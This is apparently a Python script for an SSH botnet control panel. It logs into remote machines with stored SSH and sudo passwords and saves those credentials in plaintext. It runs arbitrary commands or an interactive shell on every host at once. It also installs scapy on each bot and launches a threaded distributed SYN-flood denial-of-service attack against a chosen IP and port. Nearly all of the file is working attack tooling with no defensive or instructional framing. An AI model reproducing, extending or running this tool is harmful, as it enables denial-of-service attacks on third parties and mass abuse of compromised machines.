import sys
import os
import json
from colorama import init, Fore
from scapy.all import IP, TCP, send
import threading
import time

try:
    from pexpect import pxssh
    import pexpect
except ImportError:
    print("pexpect not available - install with `pip install pexpect`")
    sys.exit(1)

init(autoreset=True)

BOTNET_FILE = "botnet.json"

def clear_screen():
    os.system('cls' if os.name == 'nt' else 'clear')

def connect_ssh(host, port, user, password):
    try:
        session = pxssh.pxssh()
        session.login(host, user, password, port=port, auto_prompt_reset=True)
        return session
    except Exception as e:
        print(f"{Fore.RED}Failed to connect to {host}:{port} - {e}")
        return None

def send_command(session, command):
    try:
        session.sendline(command)
        session.prompt()
        output = session.before.decode('utf-8', errors='ignore')
        return output
    except Exception as e:
        return f"Error: {e}"

def send_command_sudo(session, command, sudo_password):
    try:
        session.sendline(f"sudo -S {command}")
        i = session.expect(['password', pexpect.TIMEOUT, session.PROMPT], timeout=2)

        if i == 0:
            session.sendline(sudo_password)
            session.prompt(timeout=30)
        elif i == 1:
            session.prompt(timeout=30)

        output = session.before.decode('utf-8', errors='ignore')
        return output
    except Exception as e:
        return f"Error: {e}"

def list_bots(botnet):
    clear_screen()
    print(f"{Fore.CYAN}{'='*60}")
    print(f"{Fore.CYAN}BOTNET - CONNECTED BOTS")
    print(f"{Fore.CYAN}{'='*60}\n")

    if not botnet:
        print(f"{Fore.YELLOW}No bots connected")
        return

    for idx, bot in enumerate(botnet, 1):
        status = f"{Fore.GREEN}CONNECTED" if bot.get('session') else f"{Fore.RED}DISCONNECTED"
        print(f"{Fore.WHITE}[{idx}] {bot['host']} | User: {bot['user']} | Status: {status}")

    print(f"\n{Fore.CYAN}{'='*60}")

def botnet_command(botnet):
    command = input(f"\n{Fore.YELLOW}Enter command to execute on all bots: {Fore.WHITE}")

    if not command:
        print(f"{Fore.RED}No command provided")
        return

    print(f"\n{Fore.CYAN}Executing command on all bots...\n")

    for idx, bot in enumerate(botnet, 1):
        session = bot.get('session')
        if not session:
            print(f"{Fore.RED}[{idx}] {bot['host']} - NOT CONNECTED")
            continue
        
        print(f"{Fore.CYAN}[{idx}] {bot['host']}:{bot['port']}")
        output = send_command(session, command)
        print(f"{Fore.WHITE}{output}")
        print(f"{Fore.CYAN}{'-'*60}")

def bash_interactive(botnet):
    print(f"\n{Fore.CYAN}Interactive Bash Shell - Type 'exit' to return to menu\n")

    while True:
        command = input(f"{Fore.GREEN}bash$ {Fore.WHITE}")

        if command.lower() == 'exit':
            break

        if not command:
            continue

        print()
        for idx, bot in enumerate(botnet, 1):
            session = bot.get('session')
            if not session:
                print(f"{Fore.RED}[{idx}] {bot['host']} - NOT CONNECTED")
                continue

            print(f"{Fore.CYAN}[{idx}] {bot['host']}:{bot['port']}")
            output = send_command(session, command)
            print(f"{Fore.WHITE}{output}")
            print(f"{Fore.CYAN}{'-'*60}")

def add_client(botnet):
    print(f"\n{Fore.CYAN}Add New Bot to Botnet\n")

    host = input(f"{Fore.YELLOW}Enter host/IP: {Fore.WHITE}")
    port = input(f"{Fore.YELLOW}Enter port (default 22): {Fore.WHITE}") or "22"
    user = input(f"{Fore.YELLOW}Enter username: {Fore.WHITE}")
    password = input(f"{Fore.YELLOW}Enter password: {Fore.WHITE}")
    sudo_password = input(f"{Fore.YELLOW}Enter sudo password (leave blank if same as SSH password): {Fore.WHITE}") or password

    try:
        port = int(port)
    except ValueError:
        print(f"{Fore.RED}Invalid port number")
        return

    print(f"\n{Fore.CYAN}Connecting to {host}:{port}...")
    session = connect_ssh(host, port, user, password)

    if session:
        bot = {
                "host": host,
                "port": port,
                "user": user,
                "password": password,
                "sudo_password": sudo_password,
                "session": session
            }
        botnet.append(bot)
        print(f"{Fore.GREEN}Bot added successfully!")
    else:
        print(f"{Fore.RED}Failed to add bot")

def execute_bot_attack(bot, target, port, count, idx):
    session = bot.get('session')
    host = bot['host']
    if not session:
        return

    sudo_password = bot.get('sudo_password', bot.get('password'))

    install_scapy = "pip3 install scapy > /dev/null 2>&1"
    send_command_sudo(session, install_scapy, sudo_password)

    attack_cmd = (
            f"python3 -c 'from scapy.all import IP, TCP, send; "
            f"[send(IP(dst=\"{target}\")/TCP(dport={port}, flags=\"S\"), verbose=0) for _ in range({count})]' "
            f"2>&1"
        )

    output = send_command_sudo(session, attack_cmd, sudo_password)

    if "Trackback" in output or "Error" in output:
        print(f"{Fore.RED}[{idx}] {host}: Attack Failed - {output.splitlines()[-1]}")
    else:
        print(f"{Fore.GREEN}[{idx}] {host}: Attack Sequence Complete ({count} packtes)")

def command_for_all(botnet):
    print(f"\n{Fore.RED}{'='*60}")
    print(f"{Fore.RED}DDoS ATTACK - DISTRIBUTED SYN FLOOD")
    print(f"{Fore.RED}{'='*60}\n")

    target = input(f"\n{Fore.YELLOW}Enter target IP: {Fore.WHITE}")
    port = input(f"{Fore.YELLOW}Enter target port: {Fore.WHITE}")
    count = input(f"{Fore.YELLOW}Enter packet count per bot (default 1000): {Fore.WHITE}") or "1000"

    try:
        port = int(port)
        count = int(count)
    except ValueError:
        print(f"{Fore.RED}Invalid port or count")
        return

    print(f"\n{Fore.CYAN}Initializing concurrent attack threads...")
    threads = []

    for idx, bot in enumerate(botnet, 1):
        session = bot.get('session')
        if not session:
            print(f"{Fore.RED}[{idx}] {bot['host']} - SKIPPING (Not Connected)")
            continue

        t = threading.Thread(target=execute_bot_attack, args=(bot, target, port, count, idx))
        threads.append(t)
        t.start()
        print(f"{Fore.YELLOW}[{idx}] {bot['host']} - Thread Started")

    print(f"\n{Fore.CYAN}Waiting for all bots to finish...")

    for t in threads:
        t.join()

    print(f"\n{Fore.GREEN}Distributed attack sequence completed.")

def save_botnet(botnet):
    try:
        bot_data = []
        for bot in botnet:
            bot_data.append({
                'host': bot['host'],
                'port': bot['port'],
                'user': bot['user'],
                'password': bot['password'],
                'sudo_password': bot.get('sudo_password', bot.get('password'))
            })

        with open(BOTNET_FILE, 'w') as f:
            json.dump(bot_data, f, indent=2)

        print(f"{Fore.GREEN}Botnet saved to {BOTNET_FILE}")
    except Exception as e:
        print(f"{Fore.RED}Error saving botnet: {e}")

def load_botnet():
    botnet = []

    if not os.path.exists(BOTNET_FILE):
        return botnet

    try:
        with open(BOTNET_FILE, 'r') as f:
            bot_data = json.load(f)

        print(f"{Fore.CYAN}Loading saved botnet...")

        for bot in bot_data:
            print(f"{Fore.YELLOW}Reconnecting to {bot['host']}:{bot['port']}...")
            session = connect_ssh(bot['host'], bot['port'], bot['user'], bot['password'])

            botnet.append({
                'host': bot['host'],
                'port': bot['port'],
                'user': bot['user'],
                'password': bot['password'],
                'sudo_password': bot.get('sudo_password', bot.get('password')),
                'session': session
            })

        print(f"{Fore.GREEN}Loaded {len(botnet)} bots from {BOTNET_FILE}\n")
    except Exception as e:
        print(f"{Fore.RED}Error loading botnet: {e}")

    return botnet

def display_menu():
    print(f"\n{Fore.MAGENTA}{'='*60}")
    print(f"{Fore.MAGENTA}SSH BOTNET CONTROL PANEL")
    print(f"{Fore.MAGENTA}{'='*60}\n")
    print(f"{Fore.CYAN}[1] List Bots")
    print(f"{Fore.CYAN}[2] Execute Commands on All Bots")
    print(f"{Fore.CYAN}[3] Interactive Bash Shell")
    print(f"{Fore.CYAN}[4] Add New Bot")
    print(f"{Fore.CYAN}[5] DDoS Attack (SYN Flood)")
    print(f"{Fore.CYAN}[6] Exit and Save")
    print(f"{Fore.MAGENTA}{'='*60}")

def main():
    print(f"{Fore.RED}{'='*60}")
    print(f"{Fore.RED}SSH BOTNET")
    print(f"{Fore.RED}{'='*60}\n")

    botnet = load_botnet()

    while True:
        display_menu()
        choice = input(f"\n{Fore.YELLOW}Select an option: {Fore.WHITE}")

        match choice:
            case '1':
                list_bots(botnet)
            case '2':
                botnet_command(botnet)
            case '3':
                bash_interactive(botnet)
            case '4':
                add_client(botnet)
            case '5':
                command_for_all(botnet)
            case '6':
                print(f"\n{Fore.CYAN}Closing sessions and saving botnet...")

                for bot in botnet:
                    session = bot.get('session')
                    if session:
                        try:
                            session.logout()
                        except:
                            pass

                save_botnet(botnet)
                print(f"{Fore.GREEN}Goodbye!")
                break
            case _:
                print(f"{Fore.RED}Invalid option")

        input(f"\n{Fore.YELLOW}Press Enter to continue...")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}Interrupted! Exiting...")
        sys.exit(0)
    
